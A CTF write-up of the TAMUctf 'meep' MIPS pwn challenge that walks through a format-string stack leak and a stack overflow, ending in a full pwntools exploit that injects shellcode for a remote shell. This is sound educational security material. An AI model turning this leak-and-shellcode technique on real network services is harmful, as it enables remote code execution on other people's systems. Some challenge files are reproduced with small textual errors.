---
title: "[TAMUctf] meep Write-up"
published: 2026-03-25
description: An analysis of the TAMUctf meep challenge.
category: CTF
tags: [CTF, writeup, mips, tamuctf]
draft: false
---

# [TAMUctf] meep

## Problem Overview

- **Category**: pwn
- **Topic**: Return-oriented programming (ROP) on MIPS and the role of a format string bug (FSB)

## Problem Description

> The big Meep listens and waits. All it asks for is a name and a command...

<!--more-->
---
### Challenge Files: `Dockerfile`
```dockerfile
FROM debian:bookworm-slim

RUN apt-get update && apt-get install -y \
    qemu-user-static \
    gdbserver \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /home
COPY meep /home/meep

ARG FLAG_FILE=flag.txt
COPY ${FLAG_FILE} /home/flag.txt

# Copy  MIPS loader & libs into /lib
COPY lib-mips/* /lib/

COPY entrypoint.sh /entrypoint.sh
RUN chmod +x /entrypoint.sh

EXPOSE 1234 9001

# Run gdbserver via qemu-user-static
ENTRYPOINT ["/entrypoint.sh"]
```

The container exposes ports `1234` and `9001`. The setup also requires a flag file.

### Challenge Files: `entrypoint.sh`
```bash
#!/bin/sh

if [ "$DEBUG" = "1" ]; then
    echo "[*] Running in DEBUG mode | Debug port at 1234"
    echo "Use gdb to connect to the process by running 'target remote localhost:1234' from gdb (or gdb-multiarch)"
    exec qemu-mips-static -g 1234./meep
else
    echo "[*] Running in normal mode"
    exec qemu-mips-static./meep
```

I used the debug mode provided by the entrypoint script.

### Challenge Files: `Makefile.debug`
```makefile
NAME := meep

DOCKER_CONTEXT := default
DOCKER_GLOBAL := --context $(DOCKER_CONTEXT)
GDB_PORT := 1234
VULN_PORT := 9001

CPORTS := 9001
HPORTS := $(CPORTS)
DOCKER_RUNTIME := --read-only --tmpfs /tmp --cap-drop ALL --security-opt no-new-privileges --restart=always

build: Dockerfile
	docker $(DOCKER_GLOBAL) build -t $(NAME). --build-arg FLAG_FILE=fake-flag.txt

run:
	docker $(DOCKER_GLOBAL) run --rm -it -e DEBUG=1 -p $(GDB_PORT):$(GDB_PORT) -p $(VULN_PORT):$(VULN_PORT) --name $(NAME) $(NAME)
```

I first used a `Makefile` in fifth grade. For C projects, I generally run the required commands directly.

The `lib-mips/` directory contains `libc` and `ld` for use with ROP. The `solver-template.py` file supplies the connection details.

---
# Static Analysis
```bash
$ file meep 
meep: ELF 32-bit MSB executable, MIPS, MIPS32 rel2 version 1 (SYSV), dynamically linked, interpreter /lib/ld.so.1, BuildID[sha1]=140b4551e8ece2ef8f59a9b207d175713dc18e8f, for GNU/Linux 3.2.0, with debug_info, not stripped
```

The binary is an unstripped 32-bit MIPS executable. Although it contains debug information, I found little of it useful.

```bash
$ checksec --file=./meep
[*] '/home/bankai/Backups_/tamuctf/pwn/meep/meep/meep'
    Arch:       mips-32-big
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    RUNPATH:    b'/lib'
    Stripped:   No
    Debuginfo:  Yes
```

I initially planned to use `ROP`.

As expected, **Ghidra** showed that the program communicates over a socket.

## `main()`
```c
      do {
        do {
          iVar1 = accept(__fd,(sockaddr *)0x0,(socklen_t *)0x0);
        } while (iVar1 < 0);
        dup2(iVar1,0);
        dup2(iVar1,1);
        dup2(iVar1,2);
        greet(in_stack_ffffffc0);
        diagnostics();
        close(iVar1);
      } while( true );
```

The excerpt shows the main connection loop. The calls to `dup2` redirect `stdin`, `stdout`, and `stderr` to the socket.

`greet()` handles the greeting, and `diagnostics()` reads a second input.

## `greet()`
```c
void greet(_func_int_char_ptr *logger)

{
  code *in_a0;
  _func_int_char_ptr *my_logger;
  char name [128];
  
  send(1,"Enter admin name: ",0x12,0);
  recv(0,name,0x100,0);
  (*in_a0)(&UNK_00400f2c);
  printf(name);
  return;
}
```

The function permits a buffer overflow (`BOF`). With no relevant protection in place, the overflow can extend past the buffer and the four-byte saved frame pointer to the return address.

## `diagnostics()`
```c
void diagnostics(void)

{
  char *checker;
  char *checker2;
  char cmd [128];
  
  send(1,"Enter diagnostic command:\n",0x1b,0);
  recv(0,cmd,0x100,0);
  send(1,"Running command...\n",0x13,0);
  if (cmd[0] == ' ') {
    send(1,"Cannot start with a space!\n",0xb,0);
  }
  if (cmd[0x7f] == ' ') {
    send(1,"Cannot end with a space!\n",0xb,0);
  }
  return;
}
```

I used input without leading or trailing spaces for `diagnostics()`.

The program accepts two inputs, which suggested a two-stage approach:
1. **Disclose a value through the format string bug (FSB).**
2. **Use RET2Shellcode or ROP.**

I had limited experience with `mips` assembly and ROP gadgets. I expected the format string behavior to be more familiar across architectures, so I investigated the `FSB` first.

---
# Dynamic Analysis
## Stack Disclosure Through the Format String Bug
```bash
# test
for i in range(6, 20):
   p = remote("localhost", 9001)
   sa(b'Enter admin name:', f'%{i}$p'.encode())
   
   ru(b'Hello:\n\n')
   a = ru(b'Enter diag')
   print(a.decode().split())
   p.close()
```
I expected useful values among the first 20 arguments. In earlier tests, I had examined positions as high as 90.

Before running the loop, I used `A * 4` followed by several `%p` specifiers to locate the input.

The input appeared near the sixth position, so I began there.

```bash
[+] Opening connection to localhost on port 9001: Done
['0x3fe3d3b0']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x25372470']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x262626c8']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x40800e8c']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x3fffef08']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x3ffff410']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x40800d30']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x3ffd3354']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x4005ad']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['(nil)']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['(nil)']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x3ffbc2a8']
[] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['0x3ffbc8a0']
[*] Closed connection to localhost port 9001
[+] Opening connection to localhost on port 9001: Done
['(nil)']
```

Several values resembled addresses in the following stack excerpt:

```bash
─────────────────────────────────────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────────────────────────────────────
00:0000│ s8 sp    0x40800c88 ◂— 0x40800c88
01:0004│-0a4      0x40800c8c ◂— 0x40800c8c...
Roughly this information
```

Both `%9$p` and `%12$p` yielded stack addresses. I chose `%12$p` as a reference point because it corresponded to the saved frame pointer (`saved fp`).

After obtaining `saved fp`, I supplied the second input to `diagnostics()`. The resulting write allowed me to modify the stack frame. This approach reminded me of a Dreamhack challenge.

Because NX is disabled, I generated MIPS shellcode with pwntools.

---
# Exploit Script
```py
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF("./meep")
#context.log_level = "debug"
context.terminal = ["tmux", "splitw", "-h"]

def slog(n, a):
    return info(": ".join([n, hex(a)]))


s = lambda data: p.send(data)
sa = lambda delim, data: p.sendafter(delim, data)
sl = lambda data: p.sendline(data)
sla = lambda delim, data: p.sendlineafter(delim, data)
r = lambda num=4096: p.recv(num)
rl = lambda: p.recvline()
ru = lambda delim, drop=True: p.recvuntil(delim, drop)
l64 = lambda: u64(p.recvuntil(b"\x7f")[-6:].ljust(8, b"\x00"))
uu64 = lambda data: u64(data.ljust(8, b"\x00"))

if args.REMOTE:
    p = remote("streams.tamuctf.com", 443, ssl=True, sni="meep")
    libc = ELF("./lib-mips/libc.so.6")  # or other exact path
else:
    p = remote("localhost", 9001)
    libc = ELF("./lib-mips/libc.so.6")

# test
#for i in range(6, 20):
#    p = remote("localhost", 9001)
#    sa(b'Enter admin name:', f'%{i}$p'.encode())
#    
#    ru(b'Hello:\n\n')
#    a = ru(b'Enter diag')
#    print(a.decode().split())
#    p.close()

fmt = b'%12$p'
sa(b'Enter admin name:', fmt)

ru(b'Hello:\n\n')
a = ru(b'Enter diag')
slog("leak", int(a.split()[0][:10].decode(), 16))

cmd = int(a.split()[0][:10].decode(), 16) + -144
slog("cmd[128]", cmd)

sc = asm(shellcraft.mips.linux.sh())

s(sc.ljust(140)+p32(cmd))

p.interactive()
```

+) Reflections

For this CTF, I had to leave the skills classes to my friends. The arrangement did not go as planned.
